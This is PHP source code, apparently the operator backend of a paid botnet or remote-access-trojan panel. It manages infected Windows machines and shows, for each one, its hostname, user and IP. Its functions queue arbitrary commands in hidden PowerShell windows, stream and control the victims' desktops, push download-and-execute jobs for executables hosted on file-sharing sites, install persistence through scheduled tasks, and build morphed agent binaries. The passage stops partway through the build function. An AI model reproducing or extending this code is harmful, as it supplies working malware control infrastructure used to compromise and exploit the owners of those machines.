<?php
if (PHP_SAPI !== 'cli' && isset($_SERVER['SCRIPT_FILENAME']) && @realpath((string)$_SERVER['SCRIPT_FILENAME']) === @realpath(__FILE__)) {
    http_response_code(404);
    exit;
}
if (
    (isset($_GET['action']) && $_GET['action'] === 'stream_stats_share')
    || (isset($_POST['action']) && $_POST['action'] === 'stream_stats_share')
) {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($_POST['token'] ?? $_GET['token'] ?? '')) ?? '';
    if (!$token || !dash_can_access_token($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    $isPost = (strtoupper((string)($_SERVER['REQUEST_METHOD'] ?? 'GET')) === 'POST');
    $rotate = $isPost && !empty($_POST['rotate']);
    $share = stream_stats_share_get($pdo, $token);
    if ($isPost && ($rotate || !$share)) {
        $share = stream_stats_share_mint($pdo, $token);
        if (!$share || empty($share['share_id'])) {
            echo json_encode(['ok' => 0, 'error' => 'share']);
            exit;
        }
        dash_audit($pdo, $dashUser, $rotate ? 'stream_stats_share_rotate' : 'stream_stats_share_create', $token);
    }
    $sid = (string)($share['share_id'] ?? '');
    $key = (string)($share['access_key'] ?? '');
    echo json_encode([
        'ok' => 1,
        'share_id' => $sid,
        'url_path' => stream_stats_share_public_path($sid),
        'access_key' => $key,
        'key_display' => stream_stats_key_display($key),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (
    (isset($_GET['action']) && $_GET['action'] === 'bot_agent_share')
    || (isset($_POST['action']) && $_POST['action'] === 'bot_agent_share')
) {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($_POST['token'] ?? $_GET['token'] ?? '')) ?? '';
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    $tag = bot_agent_tag_or_default((string)($_POST['tag'] ?? $_GET['tag'] ?? ''));
    $isPost = (strtoupper((string)($_SERVER['REQUEST_METHOD'] ?? 'GET')) === 'POST');
    $rotate = $isPost && !empty($_POST['rotate']);
    $share = bot_agent_share_get($pdo, $token, $tag);
    if ($isPost && ($rotate || !$share)) {
        $share = bot_agent_share_mint($pdo, $pool, $tag);
        if (!$share || empty($share['share_id'])) {
            echo json_encode(['ok' => 0, 'error' => 'share']);
            exit;
        }
        dash_audit($pdo, $dashUser, $rotate ? 'bot_agent_share_rotate' : 'bot_agent_share_create', $token . ':' . $tag);
    }
    $payload = [
        'ok' => 1,
        'builds' => bot_agent_builds_public($pdo, $token),
        'share' => bot_agent_share_payload($share),
    ];
    echo json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_agent_build_delete') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($_POST['token'] ?? '')) ?? '';
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        dash_json_forbidden();
    }
    require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    $tag = bot_agent_tag_or_default((string)($_POST['tag'] ?? ''));
    bot_agent_builds_delete($pdo, $token, $tag);
    dash_audit($pdo, $dashUser, 'bot_agent_build_delete', $token . ':' . $tag);
    echo json_encode([
        'ok' => 1,
        'builds' => bot_agent_builds_public($pdo, $token),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bots') {
    header('Content-Type: application/json; charset=utf-8');
    $tg = (int)$dashUser['tg_id'];
    $admin = dash_is_admin($dashUser);
    $sub = ['expires_at' => null, 'active' => $admin ? 1 : 0];
    if (!$admin) {
        try {
            $bs = $pdo->prepare("SELECT expires_at, CASE WHEN expires_at > datetime('now') THEN 1 ELSE 0 END as active FROM bot_subscriptions WHERE tg_id = ?");
            $bs->execute([$tg]);
            $row = $bs->fetch(PDO::FETCH_ASSOC);
            if ($row) {
                $sub = $row;
            }
        } catch (Throwable $e) { cfmd_log('stats', 'bot_subscription query failed', $e); }
    } else {
        $sub = ['expires_at' => null, 'active' => 1];
    }
    $can = $admin || (int)($sub['active'] ?? 0) === 1;
    $pool = null;
    $agents = [];
    $jobs = [];
    if ($can) {
        try {
            $pool = bot_ensure_pool($pdo, $tg);
        } catch (Throwable $e) {
            $pool = null;
        }
        if ($pool && !empty($pool['token'])) {
            $onlineSql = (function_exists('db_is_mysql') && db_is_mysql())
                ? '(last_seen >= DATE_SUB(NOW(), INTERVAL 420 SECOND))'
                : "(datetime(last_seen) >= datetime('now','-420 seconds'))";
            try {
                $ag = $pdo->prepare("
                    SELECT id, hostname, username, os, ip, last_seen, created_at, autostart,
                           COALESCE(build_tag, '') AS build_tag,
                           COALESCE(note, '') AS note,
                           COALESCE(flag, '') AS flag,
                           COALESCE(dex_at, '') AS dex_at,
                           {$onlineSql} AS online_sql
                    FROM bot_agents WHERE pool_token = ?
                    ORDER BY created_at ASC, id ASC
                ");
                $ag->execute([(string)$pool['token']]);
            } catch (Throwable $e) {
                $ag = $pdo->prepare("
                    SELECT id, hostname, username, os, ip, last_seen, created_at, autostart,
                           COALESCE(build_tag, '') AS build_tag
                    FROM bot_agents WHERE pool_token = ?
                    ORDER BY created_at ASC, id ASC
                ");
                $ag->execute([(string)$pool['token']]);
            }
            try {
                foreach ($ag->fetchAll(PDO::FETCH_ASSOC) ?: [] as $a) {
                    $a = function_exists('bot_agent_seen_apply') ? bot_agent_seen_apply($a) : $a;
                    if (!isset($a['online'])) {
                        $a['online'] = bot_agent_online((string)($a['last_seen'] ?? ''), 420, (string)($a['id'] ?? '')) ? 1 : 0;
                    }
                    $a['autostart'] = (int)($a['autostart'] ?? 0);
                    $a['build_tag'] = bot_agent_sanitize_build_tag((string)($a['build_tag'] ?? ''));
                    $a['note'] = cfmd_utf8(substr((string)($a['note'] ?? ''), 0, 240));
                    $flg = strtolower(trim((string)($a['flag'] ?? '')));
                    $a['flag'] = in_array($flg, ['file', 'wait', 'star'], true) ? $flg : '';
                    $a['dex_at'] = (string)($a['dex_at'] ?? '');
                    unset($a['online_sql']);
                    $agents[] = $a;
                }
            } catch (Throwable $e) { cfmd_log('stats', 'bot_agents fetchAll failed', $e); }
            $sel = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_GET['agent'] ?? '')) ?? '';
            if ($sel !== '') {
                try {
                    $js = $pdo->prepare("
                        SELECT j.id, j.command, j.output, j.status, j.created_at, j.done_at
                        FROM bot_jobs j
                        JOIN bot_agents a ON a.id = j.agent_id
                        WHERE j.agent_id = ? AND a.pool_token = ?
                        ORDER BY j.id DESC LIMIT 80
                    ");
                    $js->execute([$sel, (string)$pool['token']]);
                    $jobs = array_reverse($js->fetchAll(PDO::FETCH_ASSOC) ?: []);
                    foreach ($jobs as &$j) {
                        $out = (string)($j['output'] ?? '');
                        if (strlen($out) > 16000) {
                            $out = substr($out, 0, 16000) . "\n[truncated]";
                        }
                        $j['output'] = cfmd_utf8($out);
                        $j['command'] = cfmd_utf8((string)($j['command'] ?? ''));
                    }
                    unset($j);
                } catch (Throwable $e) { cfmd_log('stats', 'bot_jobs fetch failed', $e); }
            }
        }
    }
    $discovery = null;
    if ($pool && !empty($pool['token'])) {
        try {
            $discovery = bot_pool_discovery_meta($pdo, $pool, (string)$pool['token']);
        } catch (Throwable $e) {
            $discovery = null;
        }
        try {
            require_once CFMD_ROOT . '/lib/bot_agent_build.php';
            $pool['agent'] = bot_agent_meta($pool, $pdo);
            $pool['build_progress'] = bot_agent_progress_public(bot_agent_progress_read((string)$pool['token']));
        } catch (Throwable $e) {
            $pool['agent'] = ['built' => 0, 'built_at' => '', 'size' => 0, 'toolchain' => ['ready' => false]];
        }
    }
    $flags = JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES;
    if (defined('JSON_INVALID_UTF8_SUBSTITUTE')) {
        $flags |= JSON_INVALID_UTF8_SUBSTITUTE;
    }
    echo json_encode([
        'pool' => $pool,
        'discovery' => $discovery,
        'agents' => $agents,
        'jobs' => $jobs,
        'subscription' => $sub,
        'can_use' => $can ? 1 : 0,
    ], $flags) ?: '{"error":"json_encode failed"}';
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_toggle') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    $enabled = !empty($_POST['enabled']) ? 1 : 0;
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $pdo->prepare("UPDATE bots SET enabled = ? WHERE token = ?")->execute([$enabled, $token]);
    dash_audit($pdo, $dashUser, $enabled ? 'bot_enable' : 'bot_disable', $token);
    echo json_encode(['ok' => 1, 'enabled' => $enabled]);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_agent_delete') {
    header('Content-Type: application/json; charset=utf-8');
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $_POST['agent'] ?? '') ?? '';
    if ($aid === '') {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $st = $pdo->prepare("SELECT pool_token FROM bot_agents WHERE id = ? LIMIT 1");
    $st->execute([$aid]);
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    if ($poolTok === '' || !dash_can_access_bot($pdo, $dashUser, $poolTok)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $pdo->prepare("DELETE FROM bot_jobs WHERE agent_id = ?")->execute([$aid]);
    $pdo->prepare("DELETE FROM bot_agents WHERE id = ?")->execute([$aid]);
    dash_audit($pdo, $dashUser, 'bot_agent_delete', $aid);
    echo json_encode(['ok' => 1]);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_exec') {
    header('Content-Type: application/json; charset=utf-8');
    $tg = (int)$dashUser['tg_id'];
    $admin = dash_is_admin($dashUser);
    if (!bot_subscription_active($pdo, $tg, $admin)) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', $_POST['agent'] ?? '') ?? '';
    $cmd = trim((string)($_POST['command'] ?? ''));
    $cmd = str_replace(["\0"], '', $cmd);
    if (strlen($cmd) > 8000) {
        $cmd = substr($cmd, 0, 8000);
    }
    if ($aid === '' || $cmd === '') {
        echo json_encode(['ok' => 0, 'error' => 'empty_command']);
        exit;
    }
    $st = $pdo->prepare("SELECT pool_token FROM bot_agents WHERE id = ? LIMIT 1");
    $st->execute([$aid]);
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    if ($poolTok === '' || !dash_can_access_bot($pdo, $dashUser, $poolTok)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $en = $pdo->prepare("SELECT enabled FROM bots WHERE token = ? LIMIT 1");
    $en->execute([$poolTok]);
    if (!(int)$en->fetchColumn()) {
        echo json_encode(['ok' => 0, 'error' => 'pool_off']);
        exit;
    }
    // Wrap PS-specific commands for compatibility with old agents that dispatch via cmd.exe
    // Simple commands (cd, dir, ls, whoami, etc.) work in both shells already
    $needsPs = (
        preg_match('/^\$[A-Za-z_]/', $cmd) ||
        preg_match('/\b(Get-|Set-|New-|Remove-|Invoke-|Start-Process|Start-Sleep|ForEach-Object|Where-Object|Select-Object|Out-|Write-Host)\b/i', $cmd) ||
        preg_match('/\b(irm|iwr|iex|icm|sls)\s/i', $cmd) ||
        preg_match('/\$env:/i', $cmd) ||
        preg_match('/\[Net\.|@\{|::|\|%\{|\|select|\|where/i', $cmd)
    );
    // Don't wrap if already starts with powershell/cmd/full path or is a JSON op
    if ($needsPs && !preg_match('/^(powershell|pwsh|cmd|C:\\\\)/i', $cmd) && !preg_match('/^\{/', $cmd)) {
        // Escape double quotes for embedding in outer double-quoted string
        $inner = str_replace('"', '`"', $cmd);
        $cmd = 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop -w 1 -c "' . $inner . '"';
    }
    $pdo->prepare("INSERT INTO bot_jobs (agent_id, command, status) VALUES (?,?, 'pending')")->execute([$aid, $cmd]);
    $jid = (int)$pdo->lastInsertId();
    echo json_encode(['ok' => 1, 'job_id' => $jid], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_rd_watch') {
    header('Content-Type: application/json; charset=utf-8');
    if (!bot_rd_try_load()) {
        echo json_encode(['ok' => 0, 'error' => 'rd_unavailable']);
        exit;
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
    $q = (int)($_POST['q'] ?? 1);
    if ($aid === '') {
        echo json_encode(['ok' => 0, 'error' => 'empty']);
        exit;
    }
    $st = $pdo->prepare("SELECT pool_token FROM bot_agents WHERE id = ? LIMIT 1");
    $st->execute([$aid]);
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    if ($poolTok === '' || !dash_can_access_bot($pdo, $dashUser, $poolTok)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    bot_rd_set_watch($aid, $q);
    echo json_encode(['ok' => 1, 'q' => $q > 0 ? ($q >= 2 ? 2 : 1) : 0]);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_rd_input') {
    header('Content-Type: application/json; charset=utf-8');
    if (!bot_rd_try_load()) {
        echo json_encode(['ok' => 0, 'error' => 'rd_unavailable']);
        exit;
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
    $ev = trim(str_replace(["\r", "\n"], ' ', (string)($_POST['ev'] ?? '')));
    if ($aid === '' || $ev === '') {
        echo json_encode(['ok' => 0]);
        exit;
    }
    $st = $pdo->prepare("SELECT pool_token FROM bot_agents WHERE id = ? LIMIT 1");
    $st->execute([$aid]);
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    if ($poolTok === '' || !dash_can_access_bot($pdo, $dashUser, $poolTok)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    if (strlen($ev) > 400) {
        $ev = substr($ev, 0, 400);
    }
    bot_rd_push_input($aid, $ev);
    echo json_encode(['ok' => 1]);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bot_rd_frame') {
    if (!bot_rd_try_load()) {
        http_response_code(404);
        exit;
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_GET['agent'] ?? '')) ?? '';
    $st = $pdo->prepare("SELECT pool_token FROM bot_agents WHERE id = ? LIMIT 1");
    $st->execute([$aid]);
    $poolTok = preg_replace('/[^A-Za-z0-9]/', '', (string)($st->fetchColumn() ?: '')) ?? '';
    if ($aid === '' || $poolTok === '' || !dash_can_access_bot($pdo, $dashUser, $poolTok)) {
        http_response_code(403);
        exit;
    }
    $jpg = bot_rd_frame_path($aid);
    $meta = [];
    $mp = bot_rd_meta_path($aid);
    if (is_file($mp)) {
        $meta = json_decode((string)file_get_contents($mp), true) ?: [];
    }
    if (!is_file($jpg) || filesize($jpg) < 32) {
        http_response_code(204);
        exit;
    }
    header('Content-Type: image/jpeg');
    header('Cache-Control: no-store, no-cache, must-revalidate');
    header('X-Rd-W: ' . (int)($meta['w'] ?? 0));
    header('X-Rd-H: ' . (int)($meta['h'] ?? 0));
    header('X-Rd-SW: ' . (int)($meta['sw'] ?? 0));
    header('X-Rd-SH: ' . (int)($meta['sh'] ?? 0));
    header('X-Rd-Ts: ' . (int)($meta['ts'] ?? 0));
    header('Content-Length: ' . (string)filesize($jpg));
    readfile($jpg);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_dex') {
    header('Content-Type: application/json; charset=utf-8');
    $tg = (int)$dashUser['tg_id'];
    $admin = dash_is_admin($dashUser);
    if (!bot_subscription_active($pdo, $tg, $admin)) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    $parsed = function_exists('bot_parse_dex_url') ? bot_parse_dex_url((string)($_POST['url'] ?? '')) : null;
    if (!$parsed) {
        echo json_encode(['ok' => 0, 'error' => 'bad_url']);
        exit;
    }
    if (function_exists('bot_resolve_dex_url')) {
        $resolved = bot_resolve_dex_url((string)$parsed['url']);
        if (!empty($resolved['error']) && empty($resolved['url'])) {
            echo json_encode(['ok' => 0, 'error' => (string)$resolved['error']]);
            exit;
        }
        if (!empty($resolved['error']) && $resolved['error'] === 'not_pe') {
            echo json_encode(['ok' => 0, 'error' => 'not_pe']);
            exit;
        }
        if (!empty($resolved['url'])) {
            $parsed['url'] = (string)$resolved['url'];
        }
        if (($resolved['error'] ?? '') === 'html' && !preg_match('#mediafire\.com|dropbox\.com|drive\.google\.com#i', (string)$parsed['url'])) {
            echo json_encode(['ok' => 0, 'error' => 'html']);
            exit;
        }
    }
    $pool = bot_ensure_pool($pdo, $tg);
    if (!$pool || empty($pool['token'])) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    if (!(int)($pool['enabled'] ?? 0)) {
        echo json_encode(['ok' => 0, 'error' => 'pool_off']);
        exit;
    }
    $mode = strtolower(trim((string)($_POST['mode'] ?? 'map')));
    $mode = $mode === 'run' ? 'run' : 'map';
    if ($mode === 'map' && ($parsed['ext'] ?? '') !== 'msi') {
        require_once CFMD_ROOT . '/lib/smap.php';
        if (function_exists('smap_prefetch')) {
            @smap_prefetch((string)$parsed['url']);
        }
    }
    $nativeCmd = bot_dex_command($parsed['url'], $parsed['ext'], $mode);
    $psCmd = bot_dex_command_ps($parsed['url'], $parsed['ext']);
    $one = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
    $tag = function_exists('bot_agent_sanitize_build_tag') ? bot_agent_sanitize_build_tag((string)($_POST['tag'] ?? '')) : '';
    $sql = "SELECT id, COALESCE(build_tag,'') AS build_tag FROM bot_agents WHERE pool_token = ?";
    $args = [(string)$pool['token']];
    if ($one !== '') {
        $sql .= ' AND id = ?';
        $args[] = $one;
    } elseif ($tag !== '') {
        $sql .= " AND COALESCE(build_tag,'') = ?";
        $args[] = $tag;
    }
    $st = $pdo->prepare($sql);
    $st->execute($args);
    $rows = $st->fetchAll(PDO::FETCH_ASSOC) ?: [];
    if (!$rows) {
        echo json_encode(['ok' => 0, 'error' => 'no_agents', 'queued' => 0]);
        exit;
    }
    if (function_exists('bot_agents_ensure_meta')) {
        bot_agents_ensure_meta($pdo);
    }
    $ins = $pdo->prepare("INSERT INTO bot_jobs (agent_id, command, status) VALUES (?,?, 'pending')");
    $n = 0;
    foreach ($rows as $row) {
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($row['id'] ?? '')) ?? '';
        if ($aid === '') {
            continue;
        }
        $native = bot_agent_sanitize_build_tag((string)($row['build_tag'] ?? '')) !== '';
        $ins->execute([$aid, $native ? $nativeCmd : $psCmd]);
        if (function_exists('bot_agent_mark_dex')) {
            bot_agent_mark_dex($pdo, $aid, 'wait');
        }
        $n++;
    }
    dash_audit($pdo, $dashUser, 'bot_dex', $parsed['ext'] . ' · ' . $n);
    echo json_encode(['ok' => 1, 'queued' => $n, 'ext' => $parsed['ext']], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_agent_note') {
    header('Content-Type: application/json; charset=utf-8');
    $tg = (int)$dashUser['tg_id'];
    $admin = dash_is_admin($dashUser);
    if (!bot_subscription_active($pdo, $tg, $admin)) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    $pool = bot_ensure_pool($pdo, $tg);
    if (!$pool || empty($pool['token'])) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
    if ($aid === '') {
        echo json_encode(['ok' => 0, 'error' => 'no_agent']);
        exit;
    }
    if (function_exists('bot_agents_ensure_meta')) {
        bot_agents_ensure_meta($pdo);
    }
    $note = cfmd_utf8(substr(trim((string)($_POST['note'] ?? '')), 0, 240));
    $flagIn = strtolower(trim((string)($_POST['flag'] ?? '')));
    $flag = in_array($flagIn, ['file', 'wait', 'star', ''], true) ? $flagIn : null;
    $sets = ['note = ?'];
    $args = [$note];
    if ($flag !== null && array_key_exists('flag', $_POST)) {
        $sets[] = 'flag = ?';
        $args[] = $flag;
        if ($flag === 'file') {
            $sets[] = "dex_at = datetime('now')";
        }
    }
    $args[] = $aid;
    $args[] = (string)$pool['token'];
    $pdo->prepare('UPDATE bot_agents SET ' . implode(', ', $sets) . ' WHERE id = ? AND pool_token = ?')->execute($args);
    echo json_encode(['ok' => 1, 'note' => $note, 'flag' => $flag ?? ''], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_autostart') {
    header('Content-Type: application/json; charset=utf-8');
    $tg = (int)$dashUser['tg_id'];
    $admin = dash_is_admin($dashUser);
    if (!bot_subscription_active($pdo, $tg, $admin)) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    $pool = bot_ensure_pool($pdo, $tg);
    if (!$pool || empty($pool['token'])) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    if (!(int)($pool['enabled'] ?? 0)) {
        echo json_encode(['ok' => 0, 'error' => 'pool_off']);
        exit;
    }
    $off = !empty($_POST['off']);
    $one = preg_replace('/[^a-zA-Z0-9]/', '', (string)($_POST['agent'] ?? '')) ?? '';
    $st = $pdo->prepare(
        "SELECT id, COALESCE(build_tag,'') AS build_tag FROM bot_agents WHERE pool_token = ?"
        . ($one !== '' ? ' AND id = ?' : '')
    );
    if ($one !== '') {
        $st->execute([(string)$pool['token'], $one]);
    } else {
        $st->execute([(string)$pool['token']]);
    }
    $rows = $st->fetchAll(PDO::FETCH_ASSOC) ?: [];
    if (!$rows) {
        echo json_encode(['ok' => 0, 'error' => 'no_agents', 'updated' => 0]);
        exit;
    }
    $upd = $pdo->prepare("UPDATE bot_agents SET autostart = ? WHERE id = ? AND pool_token = ?");
    $clr = $pdo->prepare("
        DELETE FROM bot_jobs
        WHERE agent_id = ? AND status = 'pending'
          AND (command LIKE '%Register-ScheduledTask%' OR command LIKE '%Schedule.Service%'
               OR command LIKE '%AS1%' OR command LIKE '%AS0%')
    ");
    $ins = $pdo->prepare("INSERT INTO bot_jobs (agent_id, command, status) VALUES (?,?, 'pending')");
    $syncs = bot_sync_urls_for_pool($pdo, $pool);
    $sync = $syncs[0] ?? '';
    if ($sync === '' && !$off) {
        echo json_encode(['ok' => 0, 'error' => 'no_bridge', 'updated' => 0]);
        exit;
    }
    $n = 0;
    foreach ($rows as $row) {
        $aid = preg_replace('/[^a-zA-Z0-9]/', '', (string)($row['id'] ?? '')) ?? '';
        if ($aid === '') {
            continue;
        }
        $clr->execute([$aid]);
        $upd->execute([$off ? 0 : 1, $aid, (string)$pool['token']]);
        $n++;
        $native = bot_agent_sanitize_build_tag((string)($row['build_tag'] ?? '')) !== '';
        if ($native) {
            $jobCmd = function_exists('bot_persist_command') ? bot_persist_command($aid, !$off) : '';
            if ($jobCmd !== '') {
                $ins->execute([$aid, $jobCmd]);
            }
            continue;
        }
        $jobCmd = $off ? bot_autostart_remove_command($aid) : bot_autostart_command($sync, $aid);
        if ($jobCmd !== '') {
            $ins->execute([$aid, $jobCmd]);
        }
    }
    dash_audit($pdo, $dashUser, $off ? 'bot_autostart_off' : 'bot_autostart', (string)$n);
    echo json_encode(['ok' => 1, 'updated' => $n, 'off' => $off ? 1 : 0], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_refresh_cmd') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $st = $pdo->prepare("SELECT stream_path FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $path = sanitize_stream_path((string)($st->fetchColumn() ?: ''));
    if ($path === '') {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    $cmd = bot_mint_launch_command($pdo, $token, $path);
    echo json_encode(['ok' => 1, 'launch_command' => $cmd], JSON_UNESCAPED_UNICODE);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bot_build_status') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($_GET['token'] ?? ''));
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    echo json_encode(bot_agent_progress_public(bot_agent_progress_read($token)), JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (isset($_GET['action']) && $_GET['action'] === 'bot_vps_health') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', (string)($_GET['token'] ?? ''));
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    $refresh = !empty($_GET['refresh']);
    require_once CFMD_ROOT . '/lib/bot_vps_health.php';
    echo json_encode([
        'ok' => 1,
        'hosts' => bot_vps_health_map($pool, $refresh),
        'primary' => panel_domain_normalize((string)($pool['bridge_host'] ?? '')),
    ], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    exit;
}

if (isset($_POST['action']) && $_POST['action'] === 'bot_build_agent') {
    header('Content-Type: application/json; charset=utf-8');
    $token = preg_replace('/[^A-Za-z0-9]/', '', $_POST['token'] ?? '');
    if (!$token || !dash_can_access_bot($pdo, $dashUser, $token)) {
        echo json_encode(['ok' => 0, 'error' => 'forbidden']);
        exit;
    }
    $tg = (int)$dashUser['tg_id'];
    if (!bot_subscription_active($pdo, $tg, dash_is_admin($dashUser))) {
        echo json_encode(['ok' => 0, 'error' => 'no_bot_sub']);
        exit;
    }
    require_once CFMD_ROOT . '/lib/bot_agent_build.php';
    require_once CFMD_ROOT . '/lib/bot_agent_morph.php';
    $st = $pdo->prepare("SELECT * FROM bots WHERE token = ? LIMIT 1");
    $st->execute([$token]);
    $pool = $st->fetch(PDO::FETCH_ASSOC);
    if (!$pool) {
        echo json_encode(['ok' => 0, 'error' => 'not found']);
        exit;
    }
    $tag = bot_agent_sanitize_build_tag((string)($_POST['tag'] ?? $_POST['build_tag'] ?? ''));
    $tag = bot_agent_tag_or_default($tag);
    $prog = bot_agent_progress_read($token);
    if (!empty($prog['running'])) {
        echo json_encode(['ok' => 1, 'queued' => 1, 'running' => 1, 'tag' => (string)($prog['tag'] ?? $tag)]);
        exit;
    }
    if (!bot_agent_builds_can_add($pdo, $token, $tag)) {
        echo json_encode(['ok' => 0, 'error' => 'max_builds']);
        exit;
    }
    $tool = bot_agent_toolchain();
    if (empty($tool['ready'])) {
        echo json_encode(['ok' => 0, 'error' => (string)($tool['reason'] ?? 'no_toolchain')]);
        exit;
    }
    $chain = [];
    if (isset($_POST['chain_on']) || isset($_POST['chain_contract']) || isset($_POST['chain_inner'])) {
        $chainFile = CFMD_ROOT . '/app/src/chain.php';
        if (is_file($chainFile)) {
            require_once $chainFile;
        }
        $chain = [
            'on' => !empty($_POST['chain_on']) ? 1 : 0,
            'contract' => strtolower(trim((string)($_POST['chain_contract'] ?? ''))),
            'inner' => strtolower(trim((string)($_POST['chain_inner'] ?? ''))),
        ];
        if (function_exists('chain_apply_build')) {
            $probe = chain_apply_build(function_exists('chain_cfg_defaults') ? chain_cfg_defaults() : [], $chain);
            if (!empty($probe['_error'])) {
                echo json_encode(['ok' => 0, 'error' => (string)$probe['_error']]);
                exit;
            }
        }
    }
    $job = [
        'token' => $token,
        'tag' => $tag,
        'host' => panel_domain_normalize((string)($_POST['host'] ?? '')),
        'morph' => bot_agent_morph_from_request($_POST),
        'chain' => $chain,
        'user_id' => (int)$dashUser['id'],
        'queued_at' => time(),
    ];
    @file_put_contents(bot_agent_job_path($token), json_encode($job, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES), LOCK_EX);
    bot_agent_progress_write($token, [
        'tag' => $tag,
        'pct' => 4,
        't' => 'step',
        'step' => 'queued',
        'line' => 'queued',
    ]);
    bot_agent_spawn_worker();
    echo json_encode(['ok' => 1, 'queued' => 1, 'running' => 1, 'tag' => $tag]);
    $finished = false;
    if (function_exists('fastcgi_finish_request')) {
        $finished = @fastcgi_finish_request();
    }
    if ($finished) {
        @ignore_user_abort(true);
        @set_time_limit(0);
